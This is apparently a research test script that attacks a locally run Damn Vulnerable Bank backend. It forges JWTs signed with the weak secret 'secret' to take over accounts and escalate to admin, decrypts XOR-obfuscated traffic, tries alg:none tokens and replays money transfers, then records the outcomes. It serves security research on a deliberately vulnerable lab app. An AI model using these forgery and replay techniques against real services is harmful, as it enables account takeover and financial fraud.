#!/usr/bin/env python3
"""
Experiment 2 — network/API security tests against the REAL Damn Vulnerable Bank
backend (BackendServer, run locally on SQLite; vulnerable app logic unchanged).

Each test drives the actual endpoints, saves the exact request/response bytes under
results/raw/exp2_<test>/, and records a before/after (baseline vs l1l3) row in
results/tables/exp2_network.csv. Outcomes are decided from the server's real response
(e.g. did a forged token return the victim's balance? did a replayed transfer debit
again?), never asserted.

Note on variants: the five flaws exercised here are SERVER/API-side. The RASP build
flavors (baseline vs l1l3) are CLIENT-side (root/emulator/pinning detection) and do
not change backend behaviour, so each server-side test is reported identically for
both variants — which is itself the finding: client RASP does not mitigate API flaws.
"""
import csv
import os
import sqlite3
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
PROJ = os.path.dirname(HERE)
sys.path.insert(0, HERE)
import exp2_lib as L  # noqa: E402

RAW = os.path.join(PROJ, "results", "raw")
TBL = os.path.join(PROJ, "results", "tables")
SQLITE = os.path.join(PROJ, "apps", "Damn-Vulnerable-Bank", "BackendServer", "dvba.dev.sqlite")

ALICE = ("alice_exp2", "Alice#Str0ngPw!")       # victim / legit user
BOB = ("bob_exp2", "Bob#Secret42!")             # second user (transfer target)
ADMIN = ("admin_exp2", "Admin#Pw!")             # seeded admin

rows = []            # (test, variant, outcome, evidence_path, notes)
VARIANTS = ["baseline", "l1l3"]


def rel(p):
    return os.path.relpath(p, PROJ)


def record(test, outcome, evdir, notes, variants=VARIANTS):
    for v in variants:
        rows.append((test, v, outcome, rel(evdir), notes))


def login(username, password, evdir=None, tag=""):
    st, dec, _ = L.post("/api/user/login", {"username": username, "password": password},
                        evdir=evdir, tag=tag or f"login_{username}")
    return (dec.get("data") or {}).get("accessToken")


def profile(token, evdir=None, tag=""):
    st, dec, _ = L.post("/api/user/profile", None, token=token, evdir=evdir, tag=tag)
    return st, dec


def sqlite_exec(q, params=()):
    con = sqlite3.connect(SQLITE)
    cur = con.cursor()
    cur.execute(q, params)
    con.commit()
    out = cur.fetchall()
    con.close()
    return out


def setup():
    """Register users via the real API; seed admin flag + one approved beneficiary
    (alice->bob) directly in SQLite as test fixturing (documented)."""
    ev = os.path.join(RAW, "exp2_setup")
    for (u, p) in (ALICE, BOB, ADMIN):
        L.post("/api/user/register", {"username": u, "password": p}, evdir=ev, tag=f"register_{u}")
    # seed admin privilege (test fixture)
    sqlite_exec("UPDATE users SET is_admin=1 WHERE username=?", (ADMIN[0],))
    # fetch account numbers
    accts = {u: a for (u, a) in sqlite_exec(
        "SELECT username, account_number FROM users WHERE username IN (?,?,?)",
        (ALICE[0], BOB[0], ADMIN[0]))}
    # alice adds bob as beneficiary, then seed it approved (so a legit transfer works)
    at = login(*ALICE, evdir=ev)
    L.post("/api/beneficiary/add", {"account_number": accts[BOB[0]]}, token=at, evdir=ev, tag="alice_add_bob")
    sqlite_exec("UPDATE beneficiaries SET approved=1 WHERE account_number=? AND beneficiary_account_number=?",
                (accts[ALICE[0]], accts[BOB[0]]))
    return accts


def balance_of(acct):
    r = sqlite_exec("SELECT balance FROM users WHERE account_number=?", (acct,))
    return r[0][0] if r else None


# ---------------- tests ----------------
def t1_cleartext(accts):
    ev = os.path.join(RAW, "exp2_t1_cleartext")
    st, dec, raw = L.get("/api/health/check", evdir=ev, tag="health_http")
    ok = (st == 200)
    record("cleartext_transport", "succeeded" if ok else "blocked", ev,
           "Backend serves plain HTTP on :3000 (no TLS listener); client uses http://. "
           "Cleartext accepted — nothing to pin in either variant.")


def t2_weak_crypto(accts):
    ev = os.path.join(RAW, "exp2_t2_weakcrypto")
    # capture a real response and show we recover plaintext with the hardcoded key
    st, dec, raw = L.get("/api/health/check", evdir=ev, tag="capture")
    import json as _j
    enc_data = _j.loads(raw)["enc_data"]
    recovered = L.dec(enc_data)
    L._save(ev, "decrypted.txt", f"on_wire enc_data:\n{enc_data}\n\nrecovered plaintext (XOR key 'amazing'):\n{recovered}")
    ok = "message" in recovered
    record("weak_payload_crypto", "succeeded" if ok else "blocked", ev,
           "Request/response bodies are XOR(key='amazing')+base64; fully reversible, "
           "so MITM reads/modifies all traffic. Recovered plaintext from captured response.")


def t3_jwt_forgery(accts):
    ev = os.path.join(RAW, "exp2_t3_jwt_forgery")
    # attacker never knows alice's password; forge a token for her username
    forged = L.forge_jwt({"username": ALICE[0], "is_admin": False})
    L._save(ev, "forged_token.txt", forged)
    st, dec = profile(forged, evdir=ev, tag="profile_with_forged_token")
    data = dec.get("data") or {}
    ok = str(data.get("account_number", "")) == str(accts[ALICE[0]])
    record("jwt_forgery_takeover", "succeeded" if ok else "blocked", ev,
           f"JWT is HS256 signed with literal secret 'secret'. Forged token for "
           f"'{ALICE[0]}' (no password) returned her account/balance={data.get('balance')}. "
           "Full account takeover.")


def t4_alg_none(accts):
    ev = os.path.join(RAW, "exp2_t4_alg_none")
    tok = L.forge_jwt_none({"username": ALICE[0], "is_admin": False})
    L._save(ev, "none_token.txt", tok)
    st, dec = profile(tok, evdir=ev, tag="profile_alg_none")
    data = dec.get("data") or {}
    accepted = str(data.get("account_number", "")) == str(accts[ALICE[0]])
    # outcome from the attacker's view: 'succeeded' only if server accepted the unsigned token
    record("jwt_alg_none", "succeeded" if accepted else "blocked", ev,
           f"Unsigned (alg:none) token -> server response: {dec.get('data')}. "
           "jsonwebtoken ^8.5.1 verify(token,'secret') " +
           ("ACCEPTED it." if accepted else "rejected it (expected); the exploitable path is the weak secret, test t3."))


def t5_admin_privesc(accts):
    ev = os.path.join(RAW, "exp2_t5_admin_privesc")
    # bob adds alice as beneficiary -> pending; attacker forges ADMIN token to approve it
    bt = login(*BOB, evdir=ev)
    L.post("/api/beneficiary/add", {"account_number": accts[ALICE[0]]}, token=bt, evdir=ev, tag="bob_add_alice_pending")
    pend = sqlite_exec("SELECT id FROM beneficiaries WHERE account_number=? AND beneficiary_account_number=? AND approved=0",
                       (accts[BOB[0]], accts[ALICE[0]]))
    if not pend:
        record("admin_privilege_escalation", "error", ev, "could not create pending beneficiary")
        return
    bid = pend[0][0]
    forged_admin = L.forge_jwt({"username": ADMIN[0], "is_admin": True})
    st, dec, _ = L.post("/api/beneficiary/approve", {"id": bid}, token=forged_admin, evdir=ev, tag="forged_admin_approve")
    approved = sqlite_exec("SELECT approved FROM beneficiaries WHERE id=?", (bid,))[0][0]
    ok = bool(approved)
    record("admin_privilege_escalation", "succeeded" if ok else "blocked", ev,
           "Admin-only approve endpoint reached with a forged token for the admin "
           f"username (no admin password). Beneficiary id={bid} approved={bool(approved)}.")


def t6_replay(accts):
    ev = os.path.join(RAW, "exp2_t6_replay")
    at = login(*ALICE, evdir=ev)
    # legit transfer alice->bob of 100 (approved beneficiary from setup)
    before_a, before_b = balance_of(accts[ALICE[0]]), balance_of(accts[BOB[0]])
    body = {"to_account": accts[BOB[0]], "amount": 100}
    st, dec, _ = L.post("/api/balance/transfer", body, token=at, evdir=ev, tag="transfer_original")
    mid_a, mid_b = balance_of(accts[ALICE[0]]), balance_of(accts[BOB[0]])
    # replay the SAME authenticated request 3x
    replays = []
    for i in range(1, 4):
        st2, dec2, _ = L.post("/api/balance/transfer", body, token=at, evdir=ev, tag=f"replay_{i}")
        replays.append(((dec2.get("data") or {}).get("message"), balance_of(accts[BOB[0]])))
    after_a, after_b = balance_of(accts[ALICE[0]]), balance_of(accts[BOB[0]])
    # replay succeeded if bob kept being credited beyond the single original transfer
    ok = after_b > mid_b
    L._save(ev, "balances.json", {"alice": [before_a, mid_a, after_a],
                                  "bob": [before_b, mid_b, after_b], "replays": replays})
    record("replay_transfer", "succeeded" if ok else "blocked", ev,
           f"Captured one authenticated transfer (100) then replayed it 3x. Bob balance "
           f"{before_b}->{mid_b}(after 1)->{after_b}(after replays). No nonce/idempotency: "
           "each replay re-executed the debit/credit." )


def main():
    os.makedirs(TBL, exist_ok=True)
    accts = setup()
    for t in (t1_cleartext, t2_weak_crypto, t3_jwt_forgery, t4_alg_none, t5_admin_privesc, t6_replay):
        try:
            t(accts)
        except Exception as e:
            record(t.__name__, "error", os.path.join(RAW, "exp2_errors"), f"{type(e).__name__}: {e}")
    out = os.path.join(TBL, "exp2_network.csv")
    with open(out, "w", newline="") as f:
        w = csv.writer(f)
        w.writerow(("test", "variant", "outcome", "evidence_path", "notes"))
        w.writerows(rows)
    print(f"wrote {out}\n")
    seen = set()
    for (t, v, o, e, n) in rows:
        if t not in seen:
            seen.add(t)
            print(f"  {t:28s} {o:10s} {n[:80]}")


if __name__ == "__main__":
    main()
